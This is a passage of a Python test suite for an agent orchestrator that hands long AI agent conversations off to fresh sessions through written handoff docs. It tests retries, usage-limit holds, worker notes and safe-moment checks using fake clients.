        start_fresh makes (nothing asked) says so, as the model cycle a turn leaves open for a moment does. words: a card
        of that text comes on the board at the first look, as the person's go did on Dec 4. What happened: {looks,
        card}."""
        one = mine._running[lane]
        real, seen = one._nothing_running, {"looks": 0}

        def look(*args, **kwargs):
            if not args and not kwargs and self.stage(lane) == "written":
                seen["looks"] += 1
                seen.setdefault("at", time.monotonic())
                if words and "card" not in seen:
                    seen["card"] = self.say(lane, "The go", words)
                if time.monotonic() - seen["at"] < seconds:
                    return False
            return real(*args, **kwargs)

        one._nothing_running = look
        return seen

    def test_a_card_waiting_when_the_doc_is_kept_goes_to_the_new_conversation_though_something_of_the_old_one_runs_a_moment_longer(self):
        self.wake_with_no_notes = True
        # Dec 4: a model cycle still open for under a second kept the end from happening, the go (waiting on the board
        # since the same second) went to the old conversation, which made a second doc
        mine, lane, folder, handoffs = self.writes("end-wait")
        seen = self.runs_a_while(mine, lane, 0.4, "words of the go")
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.due_now(lane)
            self.assertTrue(until(lambda: "card" in seen, 20), mine.notes)
            self.assertEqual(self.reply_of(seen["card"], 60), "ECHO: words of the go")
        self.assertGreaterEqual(seen["looks"], 2)       # it looked again, four times a second
        self.assertEqual(len(self.handoff_prompts()), 1)        # one doc, never a second one for the card
        self.assertEqual(self.logged("new_session"), ["fake-session-1", "fake-session-2"])
        sent = self.prompts_sent()
        woke = next(i for i, p in enumerate(sent) if "not from a card" in p)
        went = next(i for i, p in enumerate(sent) if "words of the go" in p)
        self.assertLess(woke, went)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 20), mine.notes)
        self.assertFalse(self.said(mine, "did not end for its handoff doc"), mine.notes)

    def test_a_conversation_that_still_cannot_end_for_its_kept_doc_is_looked_at_again_within_seconds_with_no_card(self):
        self.wake_with_no_notes = True
        for name, value in (("END_WAIT", 0.3), ("END_AGAIN", 1)):
            patch = mock.patch.object(lanes, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        mine, lane, folder, handoffs = self.writes("end-again")
        seen = self.runs_a_while(mine, lane, 2.5)
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.due_now(lane)
            # nothing came after the doc, and nothing of the old conversation ran again: only time ends it
            self.assertTrue(until(lambda: self.logged("new_session") == ["fake-session-1", "fake-session-2"], 40),
                            (self.entry(lane), mine.notes))
        self.assertTrue(self.said(mine, "did not end for its handoff doc: something of its agent ran first"), mine.notes)
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 20), mine.notes)

    def test_a_kept_doc_lost_when_the_conversation_ends_for_it_is_looked_for_again_by_time_while_stopped_workers_wait(self):
        mine, lane, folder, handoffs = self.writes("lost-again")
        self.use(150000)
        card, note = self.keep_doc(mine, lane, handoffs, exists=False)
        one = mine._running[lane]
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.assertTrue(until(lambda: self.said(mine, "its handoff doc %s is gone" % self.doc_of(handoffs, lane).name),
                                  30), mine.notes)
        self.assertTrue(until(lambda: one._look_at is not None, 10))
        self.assertAlmostEqual(one._look_at - acp.clock(), lanes.DOC_AGAIN[0], delta=10)

    def carried(self, mine, wait=60):
        """The poll's own call (carry_handoffs) made, the starts it began finished: the threads."""
        threads = mine.carry_handoffs()
        for thread in threads:
            thread.join(wait)
        return threads

    def test_a_kept_doc_a_lane_was_held_off_for_is_started_from_the_poll_with_the_notes_and_no_card(self):
        mine, lane, folder, handoffs = self.writes("carry-held")
        card, note = self.keep_doc(mine, lane, handoffs, held=True)        # the wake was held off: nothing started it
        self.ended(mine, lane)
        self.assertTrue(until(lambda: mine.running() == [], 10), mine.notes)
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        posts = self.posts()
        self.assertEqual(len(self.carried(mine)), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 30), (self.entry(lane), mine.notes))
        first = next(p for p in self.prompts_sent() if "not from a card" in p)
        self.assertIn(str(note), first)
        self.assertIn(DOC.strip().split("\n")[-1], first)
        self.assertEqual(self.posts(), posts)
        self.assertEqual(self.carried(mine), [])        # it is answered: nothing more to start
        self.assertEqual(mine._carried, {})

    def test_a_lane_the_boards_answer_names_no_folder_for_is_not_started_from_the_poll(self):
        # follow_folders ends an agent whose lane the board's answer does not name: a start there would be ended at the
        # next poll and made again at the one after, a new conversation each time
        mine, lane, folder, handoffs = self.writes("carry-unnamed")
        card, note = self.keep_doc(mine, lane, handoffs, held=True)
        self.ended(mine, lane)
        self.assertTrue(until(lambda: mine.running() == [], 10), mine.notes)
        self.assertEqual(mine.carry_handoffs({"another": str(folder)}), [])
        self.assertEqual(mine.carry_handoffs({}), [])
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        threads = mine.carry_handoffs({lane: str(folder)})       # named: started as with an older board's answer
        self.assertEqual(len(threads), 1)
        for thread in threads:
            thread.join(60)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 30), (self.entry(lane), mine.notes))

    def test_an_idle_end_with_a_kept_doc_is_started_from_the_poll(self):
        # the conversation went off (33 quiet minutes) with its doc kept and nothing ended it for the doc
        mine, lane, folder, handoffs = self.writes("carry-idle")
        patch = mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", False)
        patch.start()
        try:
            card, note = self.keep_doc(mine, lane, handoffs)
            self.assertTrue(mine.went_off(mine._running[lane]))
        finally:
            patch.stop()
        self.assertEqual(mine.running(), [])
        self.assertEqual((self.entry(lane)["state"], self.stage(lane)), ("off", "written"))
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertEqual(len(self.carried(mine)), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 30), (self.entry(lane), mine.notes))
        self.assertTrue(any("not from a card" in p and str(note) in p for p in self.prompts_sent()))

    def test_an_operator_restart_with_a_kept_doc_starts_the_new_conversation_from_the_poll(self):
        mine, lane, folder, handoffs = self.writes("carry-restart")
        card, note = self.keep_doc(mine, lane, handoffs, held=True)
        self.ended(mine, lane)
        mine.close_all()
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.assertEqual(again.running(), [])
        self.assertEqual(len(self.carried(again)), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 30), (self.entry(lane), again.notes))
        self.assertTrue(any("not from a card" in p and str(note) in p for p in self.prompts_sent()))

    def test_an_operator_restart_during_the_first_message_starts_the_new_conversation_again_from_the_poll(self):
        mine, lane, folder, handoffs = self.writes("carry-first", FAKE_ACP_TAKES="30")
        card, note = self.keep_doc(mine, lane, handoffs, name="take your time")
        self.ended(mine, lane)
        self.assertTrue(until(lambda: any("not from a card" in p for p in self.prompts_sent()), 30), mine.notes)
        mine.close_all()
        self.assertEqual(self.stage(lane), "fresh due")
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.assertEqual(again.running(), [])        # nothing was open: it is not brought back by the start itself
        self.assertEqual(len(self.carried(again)), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-3", 30), (self.entry(lane), again.notes))
        self.assertEqual(len([p for p in self.prompts_sent() if "started right after" in p]), 2)

    def test_a_conversation_that_crashed_while_writing_its_doc_is_brought_back_by_the_poll_to_write_it_with_no_card(self):
        mine, lane, folder, handoffs = self.writes("carry-crash")
        note = handoffs / "worker-20261106-demo-1.md"
        handoffs.mkdir(parents=True, exist_ok=True)
        note.write_text("A worker's note: the icon is half done.\n")
        note.chmod(0o600)
        card = self.say(lane, "Worker's card", "words of the worker's card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the worker's card")
        mine.close_all()
        # the program ended in the doc turn with no card held: the record says failed and the doc due, notes waiting
        self.rewrite(lane, state="failed", reason="the agent's program ended", usage={"used": 150000, "size": 200000},
                     handoff={"stage": "due", "since": FIXED, "doc": None, "tries": 1,
                              "notes": [{"key": "worker-1", "card": card, "name": "worker-demo-1", "path": str(note)}]})
        self.use(150000)
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.assertEqual(again.running(), [])
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.assertEqual(len(self.carried(again)), 1)
            self.assertTrue(until(lambda: self.stage(lane) in ("fresh due", None), 30), (self.entry(lane), again.notes))
        self.assertEqual(self.doc_of(handoffs, lane).read_text(), DOC)
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertTrue(until(lambda: any("started right after" in p and str(note) in p for p in self.prompts_sent()), 40),
                        again.notes)
        self.assertEqual(self.logged("new_session"), ["fake-session-1", "fake-session-2"])

    def test_a_start_the_plans_mark_holds_back_stays_silent_and_goes_once_the_usage_is_under_the_mark(self):
        mine, lane, folder, handoffs, limits = self.claude("carry-limit")
        limits.write_text(json.dumps({"five_hour": {"used_percentage": 98, "resets_at": time.time() + 3600}}))
        card, note = self.keep_doc(mine, lane, handoffs, held=True)
        self.ended(mine, lane)
        self.assertTrue(until(lambda: mine.running() == [], 10), mine.notes)
        before = len(mine.notes)
        for _ in range(3):
            self.assertEqual(self.carried(mine), [])
            self.move(1)
        self.assertEqual(mine.notes[before:], [])       # silent, by rule
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertEqual(mine._carried[lane]["fails"], 0)
        self.assertEqual([c for c in self.board.state().get("crashes") or [] if c["box"] == card], [])      # no pop-up
        limits.write_text(json.dumps({"five_hour": {"used_percentage": 40, "resets_at": time.time() + 3600}}))
        self.assertEqual(len(self.carried(mine)), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 30), (self.entry(lane), mine.notes))

    def test_refused_starts_are_tried_again_after_1_2_5_then_10_minutes_and_the_second_one_in_a_row_tells_the_person_once(self):
        mine, lane, folder, handoffs = self.writes("carry-refused")
        mine.table["fake"]["env"]["FAKE_ACP_NEW_SESSION"] = "fail"
        card, note = self.keep_doc(mine, lane, handoffs, held=True)
        self.ended(mine, lane)
        self.assertTrue(until(lambda: mine.running() == [], 10), mine.notes)
        clock = [1000.0]
        mine._clock = lambda: clock[0]
        crashes = lambda: [c for c in self.board.state().get("crashes") or [] if c["box"] == card]
        gaps = []
        for tries in range(1, 6):
            threads = self.carried(mine)
            self.assertEqual(len(threads), 1, (tries, mine.notes[-4:]))
            self.assertTrue(until(lambda: mine._carried[lane]["fails"] == tries, 20), (tries, mine.notes[-4:]))
            gaps.append(int(mine._carried[lane]["at"] - clock[0]))
            self.assertEqual(self.carried(mine), [])        # not before its time
            clock[0] = mine._carried[lane]["at"]
            if tries == 1:
                self.assertEqual(crashes(), [])
        self.assertEqual(gaps, [60, 120, 300, 600, 600])
        self.assertTrue(until(lambda: len(crashes()) == 1, 10), self.board.state().get("crashes"))      # once, at the second
        one = crashes()[0]
        self.assertFalse(one["restartable"])
        self.assertIn("program won't start", one["text"])        # the board's own words for a program that did not start
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])       # none of the tries opened a session
        self.assertEqual(self.picked_up(), [])      # and the old conversation was never picked up in its place
        self.assertEqual(self.stage(lane), "fresh due")
        self.assertGreaterEqual(self.tries(lane), 6)
        # the board's next poll wants the lane for a card: the card's start goes first, and the poll starts nothing too
        del mine.table["fake"]["env"]["FAKE_ACP_NEW_SESSION"]
        clock[0] += 700
        nxt = self.say(lane, "Next", "words after the refusals")
        wanted = [{"lane": lane, "folder": str(folder), "project": folder.name, "since": time.time(), "trusted": True}]
        threads = mine.want(wanted)
        self.assertEqual(len(threads), 1)
        self.assertEqual(mine.carry_handoffs(), [])         # the card's start holds the lane
        for thread in threads:
            thread.join(60)
        self.assertEqual(self.reply_of(nxt, 60), "ECHO: words after the refusals")
        self.assertEqual(self.logged("new_session"), ["fake-session-1", "fake-session-2"])

    def test_a_new_conversation_no_card_started_that_cannot_start_is_not_replaced_by_the_old_one_and_the_poll_starts_it_later(self):
        mine, lane, folder, handoffs = self.writes("no-fallback")
        mine.table["fake"]["env"]["FAKE_ACP_NEW_SESSION"] = "fail"
        card, note = self.keep_doc(mine, lane, handoffs)
        self.ended(mine, lane)
        self.assertTrue(until(lambda: self.said(mine, "which no card started"), 30), mine.notes)
        time.sleep(1)
        self.assertEqual(mine.running(), [])        # the old conversation is not picked up to listen with nothing to do
        self.assertEqual(self.picked_up(), [])
        kept = self.entry(lane)["handoff"]
        self.assertEqual((kept["stage"], kept["tries"], [one["path"] for one in kept["notes"]]), ("fresh due", 2, [str(note)]))
        # the program starts again: the poll's call starts it from the doc, with the notes
        del mine.table["fake"]["env"]["FAKE_ACP_NEW_SESSION"]
        self.assertEqual(len(self.carried(mine)), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 30), (self.entry(lane), mine.notes))
        self.assertEqual(self.picked_up(), [])

    FAILED = "an agent failed (lane %s): its first message after the handoff ended with max_tokens, not end_turn"

    def test_a_first_message_that_ends_without_end_turn_fails_the_new_conversation_and_the_poll_starts_it_again(self):
        mine, lane, folder, handoffs = self.writes("no-end-turn", FAKE_ACP_STOP="max_tokens")
        card, note = self.keep_doc(mine, lane, handoffs, name="worker stop early")
        self.ended(mine, lane)
        self.assertTrue(until(lambda: self.said(mine, self.FAILED % lane) == 1 and self.tries(lane) == 2, 30),
                        (self.entry(lane), mine.notes))
        self.assertEqual(self.entry(lane)["session"], "fake-session-1")      # the record never moved to it
        self.assertEqual(self.stage(lane), "fresh due")
        del mine.table["fake"]["env"]["FAKE_ACP_STOP"]
        self.assertEqual(len(self.carried(mine)), 1)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-3", 30), (self.entry(lane), mine.notes))
        self.assertTrue(until(lambda: self.stage(lane) is None, 20), self.entry(lane))

    def test_a_first_turn_that_keeps_failing_is_started_again_by_the_poll_and_the_second_failure_tells_the_person_once(self):
        mine, lane, folder, handoffs = self.writes("keeps-failing", FAKE_ACP_STOP="max_tokens")
        card, note = self.keep_doc(mine, lane, handoffs, name="worker stop early")
        self.ended(mine, lane)
        self.assertTrue(until(lambda: self.said(mine, self.FAILED % lane) == 1 and self.tries(lane) == 2, 30),
                        (self.entry(lane), mine.notes))
        clock = [1000.0]
        mine._clock = lambda: clock[0]
        crashes = lambda: [c for c in self.board.state().get("crashes") or [] if c["box"] == card]
        for failed in (1, 2, 3):
            self.assertEqual(len(self.carried(mine)), 1, (failed, mine.notes[-4:]))     # started again when its time came
            self.assertTrue(until(lambda: self.said(mine, self.FAILED % lane) == failed + 1
                                  and self.tries(lane) == failed + 2, 30), (failed, self.entry(lane), mine.notes[-4:]))
            self.assertEqual(self.carried(mine), [])    # sees it failed, counts it and waits
            self.assertEqual(mine._carried[lane]["fails"], failed)
            clock[0] = mine._carried[lane]["at"]
            if failed == 1:
                self.assertEqual(crashes(), [])
            else:
                self.assertTrue(until(lambda: len(crashes()) == 1, 10), (failed, self.board.state().get("crashes")))
        self.assertIn("couldn't be started again", crashes()[0]["text"])     # a start that happened and failed: "other"
        self.assertFalse(crashes()[0]["restartable"])

    def test_a_kept_doc_with_no_stopped_workers_starts_the_new_conversation_at_once_with_the_words_for_none(self):
        self.wake_with_no_notes = True
        mine, lane, folder, handoffs = self.writes("wake-nobody")
        card, note = self.keep_doc(mine, lane, handoffs, notes=False)
        posts = self.posts()
        self.ended(mine, lane)
        self.assertTrue(until(lambda: self.logged("new_session") == ["fake-session-1", "fake-session-2"], 30), mine.notes)
        self.assertTrue(until(lambda: any("not from a card" in p for p in self.prompts_sent()), 20), mine.notes)
        first = next(p for p in self.prompts_sent() if "not from a card" in p)
        self.assertIn("no worker was stopped for it, so no note waits", first)
        self.assertIn("start it now. Otherwise end your turn with nothing written", first)
        self.assertIn(DOC.strip().split("\n")[-1], first)       # on top of the handoff doc
        self.assertNotIn("left these notes", first)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 20), mine.notes)
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [] and not self.board.holds_claim(lane), 20))
        self.assertEqual(self.posts(), posts)
        self.assertEqual(mine._wake_notes, {})
        self.assertFalse(any("have no worker tied to their cards yet" in p for p in self.prompts_sent()))   # none to ask about

    def test_a_codex_lane_with_no_stopped_workers_is_woken_with_the_same_words(self):
        self.wake_with_no_notes = True
        self.goes_ahead()
        self.use(1000)
        lane, folder = self.lane("wake-codex-nobody")
        mine = self.duo_lanes()
        mine.follow(self.ASKS["claude"])
        with mock.patch.object(lanes, "now", lambda: FIXED):
            mine.start(lane, "codex", "", "", str(folder), "wake-codex-nobody")
        first = self.say(lane, "First", "words of the first card")
        self.assertEqual(self.reply_of(first), "ECHO: words of the first card")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        handoffs = self.handoffs_of(lane)
        card, note = self.keep_doc(mine, lane, handoffs, notes=False)
        self.ended(mine, lane)
        self.assertTrue(until(lambda: self.entry(lane)["session"] not in ("fake-codex-1", None)
                              and mine.running() == [lane], 40), (self.entry(lane), mine.notes))
        self.assertTrue(any("not from a card" in p and "no worker was stopped for it" in p for p in self.prompts_sent()),
                        self.prompts_sent()[-3:])

    def unpicked(self, card, note):
        """What the agent is told of notes no worker was started for: the message, once."""
        asked = [p for p in self.prompts_sent() if "have no worker tied to their cards yet" in p]
        self.assertEqual(len(asked), 1, asked)
        self.assertIn("- worker-demo-1, for card %s: %s" % (card, note), asked[0])
        self.assertIn("Nothing you write in this turn is posted on any card", asked[0])
        return asked[0]

    def test_notes_no_worker_was_started_for_after_the_wake_are_named_to_the_agent_once(self):
        mine, lane, folder, handoffs = self.writes("unpicked-wake")
        card, note = self.keep_doc(mine, lane, handoffs)
        posts = self.posts()
        self.ended(mine, lane)
        self.assertTrue(until(lambda: any("have no worker tied to their cards yet" in p for p in self.prompts_sent()), 40),
                        mine.notes)
        told = self.unpicked(card, note)
        self.assertIn("put the note's file name in its brief", told)        # Claude Code's way
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [] and not self.board.holds_claim(lane), 20))
        time.sleep(1.5)
        self.unpicked(card, note)       # once
        self.assertEqual(self.posts(), posts)

    def test_notes_no_worker_was_started_for_after_a_card_started_the_conversation_are_named_to_the_agent_once(self):
        mine, lane, folder, handoffs = self.writes("unpicked-card")
        card, note = self.keep_doc(mine, lane, handoffs, held=True)
        self.ended(mine, lane)
        self.assertTrue(until(lambda: mine.running() == [], 10), mine.notes)
        self.use(20000)
        nxt = self.next_card(mine, lane, folder, "words after the handoff")
        self.assertEqual(self.reply_of(nxt), "ECHO: words after the handoff")
        self.assertTrue(until(lambda: any("have no worker tied to their cards yet" in p for p in self.prompts_sent()), 40),
                        mine.notes)
        self.unpicked(card, note)
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [] and not self.board.holds_claim(lane), 20))
        time.sleep(1.5)
        self.unpicked(card, note)
        self.assertEqual(self.posts()[nxt], 1)

    def test_a_codex_agent_told_of_notes_no_worker_was_started_for_is_asked_for_the_call_first(self):
        self.goes_ahead()
        self.use(1000)
        lane, folder = self.lane("unpicked-codex")
        mine = self.duo_lanes()
        mine.follow(self.ASKS["claude"])
        with mock.patch.object(lanes, "now", lambda: FIXED):
            mine.start(lane, "codex", "", "", str(folder), "unpicked-codex")
        first = self.say(lane, "First", "words of the first card")
        self.assertEqual(self.reply_of(first), "ECHO: words of the first card")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        card, note = self.keep_doc(mine, lane, self.handoffs_of(lane))
        self.ended(mine, lane)
        self.assertTrue(until(lambda: any("have no worker tied to their cards yet" in p for p in self.prompts_sent()), 40),
                        mine.notes)
        told = self.unpicked(card, note)
        self.assertIn("call /worker-card for that card first", told)

    def test_a_switch_keeps_the_notes_of_workers_stopped_before_it_and_so_does_its_undoing(self):
        mine, lane, folder, handoffs = self.duo("switch-notes", "claude")
        note = handoffs / "worker-20261106-switch-1.md"
        note.write_text("A worker's note: the icon is half done.\n")
        notes = [{"key": "worker-1", "card": "m1", "name": "worker-switch-1", "path": str(note)}]
        mine.record.update(lane, handoff={"stage": "due", "since": FIXED, "doc": None, "tries": 1, "notes": notes})
        with mock.patch.object(lanes, "now", lambda: LATER):
            mine.follow(self.ASKS["claude"])
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        kept = self.entry(lane)["handoff"]
        self.assertEqual([one["path"] for one in kept["notes"]], [str(note)])      # the other agent is told of them
        # the setting going back before the conversation ended: the kept doc is not used, the notes stay named
        marks = {"stage": "written", "since": LATER, "doc": "/x/doc.md", "tries": 1, "switch": "codex", "notes": notes}
        undone = lanes._unswitched(marks, {"used": 150000, "size": 200000}, mine)
        self.assertEqual((undone["stage"], undone["notes"]), ("due", notes))
        self.assertNotIn("notes", lanes._unswitched({**marks, "notes": []}, {"used": 150000, "size": 200000}, mine))

    def test_a_folder_that_moved_is_worded_by_the_boards_other_reason_not_by_a_program_that_will_not_start(self):
        self.assertEqual(lanes.CRASH_WHY["folder"], "other")
        self.assertIn(("other", ""), server().CRASH_WHY)


# -- the safe moment's test, with a scripted client -------------------------------------

class Client:
    """What the safe moment asks of an agent's client: nothing open, unless set."""

    def __init__(self):
        self.turns = self.calls = self.asks = self.processes = self.cycles = 0

    def turns_open(self):
        return self.turns

    def open_calls(self, workers=True):
        return self.calls

    def asking(self):
        return self.asks

    def new_processes(self, workers=True):
        return self.processes

    def cycle_open(self):
        return self.cycles


class DetailClient(Client):
    """A Client that also says what its counts are made of, as acp.Client does
    (open_call_details, new_process_details)."""

    def __init__(self):
        super().__init__()
        self.rows, self.work = [], []

    def open_call_details(self, workers=True):
        return [one for one in self.rows if workers or not one["worker"]]

    def new_process_details(self, workers=True):
        return self.work

    def open_calls(self, workers=True):
        return len(self.open_call_details(workers))

    def new_processes(self, workers=True):
        return None if self.work is None else len(self.work)


class Owner:
    """The few parts of the Lanes the safe moment and the rule reach."""

    def __init__(self, folder):
        self.base, self.key_file, self.seal_file = "http://127.0.0.1:9", Path(folder) / "agent.key", None
        self.record = lanes.Record(folder)
        self.folder = Path(folder) / "operator"     # the operator's folder, where the handoffs folders are
        self.folder.mkdir(mode=0o700, exist_ok=True)
        self.notes = []
        self.handoff_percent = agent_names.HANDOFF_DEFAULT      # the board's threshold has come: none saved
        self.calls = []
        self.home = str(folder)         # the home folder every project folder is inside
        self.handoff_instructions = None
        self.limits_file = None
        self.environ = None

    def note(self, words):
        self.notes.append(words)

    def hand_off(self, mine):
        self.calls.append(mine._off_now)
        return False


class MomentCase(unittest.TestCase):
    """The setUp and helpers of the tests of the safe moment (Moment) and of what comes before the doc
    (BeforeTheDoc)."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="operator-handoff-moment-", dir="/tmp")).resolve()
        self.addCleanup(shutil.rmtree, self.root, True)
        # a handoff cannot go ahead unless a test says so: the listen waits below are those of one that cannot
        patch = mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", False)
        patch.start()
        self.addCleanup(patch.stop)
        self.owner = Owner(self.root)
        # a project a handoff can go ahead in: its session given the lane's handoffs folder, as a start gives
        # it (Orchestrator._directories), and the handoff skill
        self.project = self.root / "demo"
        self.project.mkdir(parents=True)
        self.owner.handoff_instructions = self.root / "SKILL.md"
        self.owner.handoff_instructions.write_text("A stand-in for Facilitator's handoff instructions.\n")
        self.mine = lanes.Orchestrator(self.owner, "demo", "fake", "demo-opus-20261110_000000Z", "",
                                       str(self.project), "demo")
        self.mine.handoffs, _ = lanes.handoff_folder(self.owner.folder, "demo", "demo", LATER)
        self.mine.client, self.mine.table, self.mine._listening = Client(), {"fake": {"group_check": True}}, True
        self.mine._handed_one = True      # it was handed a card since it started
        self.mine.client.background_subagents = True      # its turns end while its workers go on, as Claude's do
        self.owner.record.put({"lane": "demo", "name": self.mine.name, "agent": "fake", "state": "running",
                               "usage": None})

    def report(self, used, size=200000):
        self.mine._usage({"sessionUpdate": "usage_update", "used": used, "size": size})

    def due(self):
        return ((self.owner.record.get("demo") or {}).get("handoff") or {}).get("stage") == "due"


class Moment(MomentCase):
    def test_the_rule_is_at_or_above_the_threshold_of_a_positive_size(self):
        self.report(65999)          # just under 33 percent of 200000
        self.assertFalse(self.due())
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.report(66000)
        self.assertEqual(self.owner.record.get("demo")["handoff"],
                         {"stage": "due", "since": LATER, "doc": None, "tries": 0})
        for used, size in ((10, 0), (10, -1), (10, True), (True, 200000), (-1, 200000)):
            self.mine._judge({"used": used, "size": size}, "compacted")
            self.assertTrue(self.due(), (used, size))       # such a report says nothing
        self.assertFalse(lanes._over(None, 33) or lanes._over({"used": 1}, 33))

    def test_nothing_is_judged_and_no_doc_waits_for_its_moment_before_the_boards_threshold_comes(self):
        self.owner.handoff_percent = None           # an operator that started before the board's poll answer
        self.report(190000)
        self.report(1000)
        self.assertNotIn("handoff", self.owner.record.get("demo"))
        for stage in ("due", "winding"):
            marks = {"stage": stage, "since": 1, "doc": None, "tries": 0}
            self.owner.record.update("demo", handoff=marks)
            self.mine.rejudge()
            self.assertIsNone(self.mine._handoff_step())
            self.assertEqual(self.owner.record.get("demo")["handoff"], marks)      # kept as the record has it
        self.assertEqual(self.owner.notes, [])
        self.owner.handoff_percent = 80             # the board's answer: the conversation, at 0.5 percent, is under it
        self.mine.rejudge()
        self.assertEqual(self.owner.record.get("demo")["handoff"]["stage"], "winding")      # a winding one is kept
        self.owner.record.update("demo", handoff={"stage": "due", "since": 1, "doc": None, "tries": 0})
        self.mine.rejudge()
        self.assertIsNone(self.owner.record.get("demo")["handoff"])         # a merely due one is dropped

    def test_the_first_threshold_judges_a_conversation_still_being_brought_back(self):
        # its usage reports came before the board's first answer, which judged none, and it is not among the
        # running yet: the threshold judges it as it comes all the same. A helper, which judges no usage, is not
        folder = self.root / "lanes"
        folder.mkdir(mode=0o700)
        notes = []
        owner = lanes.Lanes(str(folder), "http://127.0.0.1:9", self.root / "agent.key", note=notes.append)
        owner.record.put({"lane": "demo", "name": "demo-opus-20261110_000000Z", "agent": "fake", "state": "running",
                          "usage": {"used": 70000, "size": 200000}})
        coming = lanes.Orchestrator(owner, "demo", "fake", "demo-opus-20261110_000000Z", "", str(self.project), "demo")
        helper = lanes._Helper(owner, "other", "fake", None, "", str(self.project), "other")
        owner._loading.update(demo=coming, other=helper)
        with mock.patch.object(lanes, "now", lambda: LATER), \
                mock.patch.object(helper, "rejudge", side_effect=AssertionError("a helper was judged")):
            owner.follow_handoff(33)
        self.assertEqual(owner.record.get("demo")["handoff"], {"stage": "due", "since": LATER, "doc": None, "tries": 0})
        self.assertIn("a handoff is due for lane demo: its conversation is at 35% of its context window (70000 of "
                      "200000 tokens), at or above the auto-handoff threshold of 33%", notes)

    def test_a_switch_doc_not_used_before_the_boards_threshold_comes_leaves_a_conversation_with_a_report_due(self):
        self.owner.handoff_percent = None
        marks = {"stage": "written", "since": 1, "doc": "/x.md", "tries": 2, "switch": "codex"}
        low = {"used": 1000, "size": 200000}
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.assertEqual(lanes._unswitched(marks, low, self.owner),
                             {"stage": "due", "since": LATER, "doc": None, "tries": 2})     # judged once it comes
        self.assertIsNone(lanes._unswitched(marks, None, self.owner))       # no report: nothing to judge
        self.owner.handoff_percent = agent_names.HANDOFF_DEFAULT
        self.assertIsNone(lanes._unswitched(marks, low, self.owner))

    def test_a_handoff_further_on_than_due_is_left_to_its_own_steps(self):
        self.owner.record.update("demo", handoff={"stage": "writing", "since": 1, "doc": None, "tries": 1})
        self.report(1000)
        self.report(190000)
        self.assertEqual(self.owner.record.get("demo")["handoff"]["stage"], "writing")
        self.assertEqual(self.owner.notes, [])

    def test_the_safe_moment_when_nothing_runs_takes_no_card_while_it_lasts(self):
        self.report(150000)
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [True])      # the step after it saw the agent taking no card
        self.assertFalse(self.mine._off_now)            # and it takes cards again at once
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [True, True])
        self.assertEqual(len([n for n in self.owner.notes if "reached a safe moment" in n]), 1)
        # due anew after a compaction, it is said again
        self.report(1000)
        self.report(150000)
        self.assertTrue(self.mine._moment())
        self.assertEqual(len([n for n in self.owner.notes if "reached a safe moment" in n]), 2)

    def test_no_safe_moment_when_nothing_is_due(self):
        self.report(1000)
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [])
        self.assertFalse(self.mine._off_now)

    def test_no_safe_moment_while_any_work_of_the_agent_runs(self):
        self.report(150000)
        hand = lanes._Hand({"box": "m1"}, 1, "words")
        work = {
            "a turn open": lambda m: setattr(m.client, "turns", 1),
            "a tool call open": lambda m: setattr(m.client, "calls", 1),
            "a request in the client": lambda m: setattr(m.client, "asks", 1),
            "a process a command started": lambda m: setattr(m.client, "processes", 1),
            "a card being handed over": lambda m: setattr(m, "_claiming", True),
            "a claim kept for an open turn": lambda m: setattr(m, "_kept", (1, "receipt")),
            "a hand-over not finished": lambda m: m._open_hands.add(hand),
            "a cut-off card": lambda m: m._cut_off.append("m1"),
            "a wake after a handoff not sent yet": lambda m: setattr(m, "_woken", [("w", "m1", "/a/note.md")]),
            "a request asked on a card": lambda m: setattr(m, "_asking", object()),
            "a request waiting to be asked": lambda m: m._requests.append(object()),
            "an answer owed its claim": lambda m: m._early.setdefault("m1", []).append(object()),
            "blocked steps owed a card": lambda m: m._owed.setdefault("m1", []).append({}),
            "blocked steps being gathered": lambda m: setattr(m, "_gathering", True),
            "late work ended": lambda m: m._late_work.append(("m1", "a build", "completed")),
            "late work being gathered": lambda m: setattr(m, "_late_gathering", True),
            "a cycle of the agent's own open": lambda m: setattr(m.client, "cycles", 1),
            "a worker's result waiting to be posted": lambda m: m._results.append(lanes._Result("m1")),
        }
